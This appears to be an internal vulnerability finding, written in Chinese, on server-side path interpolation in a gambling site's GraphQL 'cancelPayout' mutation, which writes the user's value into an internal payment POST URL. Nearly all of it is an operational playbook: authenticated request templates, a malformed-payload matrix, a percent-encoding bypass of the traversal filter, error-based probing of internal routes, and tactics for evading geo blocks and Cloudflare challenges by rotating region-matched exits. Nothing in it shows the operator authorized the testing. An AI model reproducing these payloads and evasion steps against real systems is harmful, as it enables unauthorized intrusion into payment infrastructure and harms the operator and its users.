# GFR 系博彩 GraphQL `cancelPayout`：transactionID 直拼内网 POST 写路径

> 与 kb#1023（`query transactionPaymentHistory`，GET 侧）为同族不同根字段的**第二插值入口**：
> 本条出站方法是 **POST**、目的路径是 `/transactions/{id}/cancel` 写端点，判级 high。
> 本文只记录已观测事实；百分号编码形态沿用 finding 摘要中的判读，复现时请自行复测确认。

## 0. 结论

- `mutation cancelPayout(transactionID: String!)` 把用户值原样拼进内网 URL
  `http://platform-api-proxy/payment/brands/transactions/{transactionID}/cancel`，
  400 错误体逐字回显构造后的完整 URL。
- 含空格的畸形片段**穿过字符校验并被真实作为出站 POST 发出**
  （`http_client.client_error (POST:http://...)`）⇒ 这是"路径插值 → 内网请求"的执行点，不是纯字符串拼接报错。
- 由此反解出完整内网写路径族：`POST /payment/brands/{brand}/transactions/{id}/cancel`
  （brand=8 由会话决定，不随 Host 变化）。
- 空串 / `.` / `..` / 含 `/` 的穿越被 `Empty path segment` / `Unsafe path segment` 前置拦截
  （与 query 侧同强度，未见更弱实现）⇒ 本轮**未取得内网越界数据、未跨 brand、未读他人交易**。
- finding 摘要记录的绕过判读：`'..'` 防护按**未解码原始串**判断，
  `%2e%2e` / `..%2f` 等百分号编码可绕过，内网侧二次解码 + `path.Clean` 后请求落到 `/payment/` 下任意路径；
  观测样本 `"..%2ftransactions%2f1"` 的响应与基线 `"1"` **逐字节同形**（即归一化回原路径）。
  三者（Empty / Unsafe / http_client.client_error）共同构成内网路由存在性 oracle。

## 1. 前置条件

- 一个**任意已注册普通玩家会话**：`Cookie: paseto=<PASETO>; auth-token=<AUTH_TOKEN>`。
  该站注册链宽松（见 kb#515），因此"认证级"≈"公网可达"。
- 出口需通过目标地域校验，否则 `403 / 55B` "does not accept visitors from your region"。
- 每请求轮换出口 sid、串行发送；CF challenge / geo403 记为**信道噪声**，换 sid 重试，不计阴性。

## 2. 门禁 4 条（必须同轮全绿，排除 WAF 伪造 200）

```bash
GET  /api/healthz                             # 200 / 2B  "ok"
POST /graphql {"query":"{__typename}"}        # 200 / 31B {"data":{"__typename":"Query"}}
POST /graphql {"query":"{__zzNoFieldCan95x}"} # 400 / 147B Cannot query field  （校验层活跃）
POST /graphql {"query":"{payoutMethods{__typename}}"}   # 无 Cookie → 401 / 167B ext.category=security
```

会话自证：`query{user{... on Player{id roles login}}}` → 200 / 130B，
`roles=[ROLE_USER,ROLE_PLAYER]`（自有普通玩家账号，非 admin）。

## 3. 权威文档形态

```graphql
mutation CancelTrx($transactionID: String!){cancelPayout(transactionID:$transactionID)}
```

无子选择集、无 mask、无前缀。参数名必须 `transactionID`（大小写敏感）。

## 4. 守卫层级：认证级

真匿名（无 Cookie）提交同一文档两次 → 均 `401 / 167B`
`{"message":"You need to be logged to access this field","path":["cancelPayout"],"extensions":{"category":"security"}}`。
带普通玩家会话同文 → 进入 resolver 业务层（400 + 内网 URL 回显）。

## 5. 会话态基线（"不插值、无回显"参照线）

```http
POST /graphql
Cookie: paseto=<OWN>; auth-token=<OWN>
Content-Type: application/json

{"query":"mutation CancelTrx($transactionID: String!){cancelPayout(transactionID:$transactionID)}",
 "variables":{"transactionID":"<PAYLOAD>"}}
```

| 值 | 响应形态 |
|---|---|
| `__zzTrxProbe5e7a` | 400 / 359B `payment.transaction.preprocessing_failed`，`data.id.local` 回显原值，`brand=8` |
| `1` | 400 / 344B 同上形态 |

两者都是"查库后判 unknown"，**不回显 URL** —— 作为畸形值对照的基线。

## 6. 漏洞本体：单变量畸形矩阵（只改 transactionID，逐条一次 POST）

| # | transactionID | 回显 | 判据 |
|---|---|---|---|
| m1 | `""` | 400 / 172B `Empty path segment in "http://platform-api-proxy/payment/brands/transactions//cancel".` | 内部服务名 + **写路由模板**直读 |
| m2 | `.` | 400 / 174B `Unsafe path segment ... /./cancel` | 点段被拦（防护在位） |
| m3 | `..` | 400 / 175B `Unsafe path segment ... /../cancel` | 穿越被拦 |
| m4 | `1 state`（含空格） | 400 / 176B `http_client.client_error (POST:http://platform-api-proxy/payment/brands/transactions/1 state/cancel)` | **畸形片段穿过校验并被真实 POST 发出** ⇒ 执行点硬证据 |
| m5 | `1?x=1` | 400 / 178B `payment.transaction.unknown` | 问号起当查询串，路径段只剩 `1` ⇒ 手工拼 URL |
| m6 | `1#x` | 400 / 178B 与 m5 逐字节同形 | fragment 截断 |
| m7 | `1\x` | 400 / 347B `payment.transaction.preprocessing_failed`，`data.id={"local":"1\\x","brand":8}` | 泄露 brand_id |
| m8 | `1/../../brands` | 400 / 190B `Unsafe path segment ... /1/../../brands/cancel` | 深层穿越亦拦 |

判据落点：`Empty path segment` / `Unsafe path segment` / `http_client.client_error (POST:http://platform-api-proxy/...)`
三类错误族全部出现 ⇒ `cancelPayout` 与 `transactionPaymentHistory` 同为「服务端路径插值 → 内网请求」执行点，第二入口成立。

## 7. 百分号编码形态（防护强度被降级为"可绕过"）

finding 摘要记录的判读：

- `'..'` 防护在**未解码原始串**上匹配，`%2e%2e`、`..%2f` 等编码形态不命中该规则；
- 内网侧对路径**二次解码**并 `path.Clean` 归一化；
- 观测样本：`"..%2ftransactions%2f1"` 的响应与基线 `"1"` **逐字节同形**
  ⇒ 归一化后回到原路径，说明"可控路径段"确实生效但不产生越界读取；
- 因此该入口的价值在于：**内网路由存在性 oracle**（三类错误骨架区分"存在但业务 404"与"路径非法"），
  而非直接数据读取。

> 复现建议把 `%2e%2e` / `..%2f` / `%2e%2e%2f` 系列与 m1–m8 放在同一轮单变量矩阵里跑，
> 对每个形态记录 `状态码 / 长度 / sha16`，与基线 `1` 比对；只有出现**新响应形态**才算越界。

## 8. Host / brand 对照（跨品牌面不成立）

| # | 入口 | 值 | 结果 |
|---|---|---|---|
| h1 | 主站 Host | `1 state` | 400 / 176B（与 m4 同形） |
| h2 | `Host: <白标域>`（SNI 仍为主站） | `1 state` | 403 / 553B CF 边缘拒（Host/SNI 不一致，属被墙，非应用层阴性） |
| d1 | 真 SNI 主站 | `1 state` | 400 / 176B |
| d2 | 真 SNI 白标域 | `1 state` | 400 / 176B（与 d1 **逐字节同形**） |
| br1 | 主站 | `1\x` | 400 / 347B，`brand=8` |
| br2 | 白标域 | `1\x` | 400 / 347B，`brand=8`（与 br1 逐字节同形） |

结论：同后端两域上构造出的内网 URL 与 brand 段（8）完全一致、不随 Host 变化；
内网 URL 模板本身不含 brand 段（`/payment/brands/transactions/`），brand 来自**会话身份**而非 Host。
⇒ 跨品牌查单/撤销面在本轮不成立。

## 9. 影响判定（不夸大）

- 已泄露：内部服务名 `platform-api-proxy`、payment 服务品牌级路由族（含 **`/cancel` 写路径**）、
  `brand_id=8`、`POST` 出站方法、三类错误骨架构成的路由 oracle。
- 未取得：内网越界数据、跨 brand 读写、他人交易。
- 定 **high**（较 query 侧 kb#1023 的 medium 上调一档）：出站方法是 POST 且指向 `/cancel` 语义的**写端点**，
  一旦校验实现出现差异即可直接取消内网交易，属"写路径插值面"。

## 10. 失败常见原因

| 现象 | 原因 |
|---|---|
| 401 `category=security` | Cookie 未带/过期；本接口用 **Cookie paseto**（不是 `X-Paseto` 头） |
| 400 `Cannot query field cancelPayout` | 该环境无此 mutation（版本/子图不同），本条不适用 |
| 400 `payment.transaction.unknown` | 值作为合法路径段发出后内部 404，属"请求已发出"的正常结果 |
| 403 / 55B region | 出口地域不符，换允许地域出口 |
| 403 / 553B + CF 页 | Host 与 SNI 不一致被边缘拒，属信道问题，不能记阴性 |
| 200 但不是 JSON | 落到 WAF/边缘页，先复跑 §2 门禁 |

## 11. 纪律

只打主站及其同源/同后端；只用自有会话；
`transactionID` 只用空串、`.`、`..`、`1 state`、`1?x=1`、`1/../../brands`、编码变体和非存在伪值，
**不提交任何真实第三方交易号**；不主动访问回显中的 `platform-api-proxy` / 内网 payment 主机。